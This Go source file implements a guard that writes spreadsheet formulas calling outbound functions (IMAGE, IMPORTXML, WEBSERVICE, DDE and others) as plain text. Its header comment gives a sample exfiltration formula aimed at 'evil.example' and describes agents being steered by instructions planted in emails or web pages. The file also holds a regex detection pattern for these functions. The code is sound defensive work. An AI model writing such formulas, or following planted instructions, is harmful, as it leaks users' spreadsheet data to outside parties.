package connectors

import (
	"regexp"
	"strings"
	"unicode"
)

// The formula guard of spreadsheet writes.
//
// Google Sheets writes cells as a person would type them (USER_ENTERED), so
// a value that starts with "=" becomes a live formula, and a formula can
// reach outside the spreadsheet: =IMAGE("https://evil.example/?"&A1:A100)
// hands the cells it names to that site as soon as the sheet is opened,
// IMPORTXML and its siblings fetch any address, IMPORTRANGE pulls in the
// cells of another spreadsheet, HYPERLINK makes a link that carries them;
// in Excel, WEBSERVICE fetches too, and RTD, CALL, REGISTER and DDE talk to
// other programs.
// What an agent writes may come from what it read (an email, a web
// page), where someone can plant instructions for it. So a formula that
// reaches outside is always written as text; every other one (SUM, VLOOKUP,
// IF…) stays a formula.

// outboundCall finds, in a value read by formulaText, a function that
// reaches outside the spreadsheet: one of those named, called or passed to
// another function as a value (MAP(A1:A9, IMAGE)), or a called function
// whose name starts with IMPORT (custom functions such as ImportJSON fetch
// addresses too). Spaces may stand before the parenthesis. It errs on the
// side of text: IMAGE( inside a string literal counts too.
var outboundCall = regexp.MustCompile(`(IMPORTXML|IMPORTHTML|IMPORTDATA|IMPORTFEED|IMPORTRANGE|IMAGE|HYPERLINK|WEBSERVICE|RTD|CALL|REGISTER|REGISTER\.ID|DDE|DDEAUTO) *[(),;]|(IMPORT[A-Z0-9_]*)\(`)

// guardFormula returns what to write in a cell for a text value. A formula
// that calls a function reaching outside the spreadsheet comes back as
// text, behind an apostrophe (Sheets keeps what follows as typed and does
// not show the apostrophe), with the name of that function. Any other
// value, ordinary formulas included, comes back as it is, with no name. A
// formula is a value whose first character, spaces aside, is "=", or "+",
// "-" or "@", which spreadsheets also read as the start of a formula.
func guardFormula(v string) (string, string) {
	f := formulaText(v)
	if f == "" || !strings.ContainsRune("=+-@", rune(f[0])) {
		return v, ""
	}
	m := outboundCall.FindStringSubmatch(f)
	switch {
	case m == nil:
		return v, ""
	case m[1] != "":
		return "'" + v, m[1]
	}
	return "'" + v, m[2]
}

// formulaText is a value as the guard reads it: upper case, full-width
// forms (＝ＩＭＡＧＥ（, typed on an East Asian keyboard) folded to their
// ASCII letters, invisible format characters (zero-width spaces, direction
// marks) left out, every space a plain one, and no leading space. Whatever
// a spreadsheet might take for a formula is read as one.
func formulaText(s string) string {
	var b strings.Builder
	b.Grow(len(s))
	for _, r := range s {
		switch {
		case r >= 0xFF01 && r <= 0xFF5E:
			r -= 0xFEE0
		case unicode.Is(unicode.Cf, r):
			continue
		case unicode.IsSpace(r):
			r = ' '
		}
		b.WriteRune(unicode.ToUpper(r))
	}
	return strings.TrimLeft(b.String(), " ")
}

// guardedCell is a cell the guard wrote as text: its place in the rows
// written (0-based) and the function its formula calls.
type guardedCell struct {
	Row, Col int
	Fn       string
}

// guardRows passes every text cell of rows through guardFormula. It
// returns new rows, leaving the given ones as they are, and the cells it
// wrote as text.
func guardRows(rows [][]any) ([][]any, []guardedCell) {
	out := make([][]any, len(rows))
	var guarded []guardedCell
	for i, r := range rows {
		row := make([]any, len(r))
		for j, v := range r {
			if s, ok := v.(string); ok {
				if safe, fn := guardFormula(s); fn != "" {
					v = safe
					guarded = append(guarded, guardedCell{Row: i, Col: j, Fn: fn})
				}
			}
			row[j] = v
		}
		out[i] = row
	}
	return out, guarded
}
